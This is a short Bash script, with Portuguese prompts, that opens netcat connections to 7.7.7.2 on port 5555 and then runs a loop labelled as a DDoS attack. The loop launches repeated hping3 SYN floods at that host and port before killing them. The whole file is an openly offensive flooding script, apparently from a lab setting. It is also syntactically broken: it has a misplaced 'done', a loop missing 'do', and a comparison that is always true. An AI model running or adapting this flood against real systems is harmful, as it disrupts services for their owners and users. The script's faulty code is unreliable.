#! /bin/bash
echo "Digte 1 para começar, 0 para sair"
read dado;
while [ $dado != "0"];
done
	echo "Conectando máquina 1"
		nc 7.7.7.2 5555 &
	echo "Conectando máquina 2"
		#ssh -l 2.2.2.1 &		
		nc 7.7.7.2 5555 &

	cont=0;
	while [ "$cont"!="3" ];
	do
		echo "Ataque ddos"
		sleep 5;
		hping3 7.7.7.2 -p 5555 -S &
		sleep 10;	
		cont=$((cont+1));
	done
		pkill hping3
		echo "Fim do Ataque"
	read dado;

done
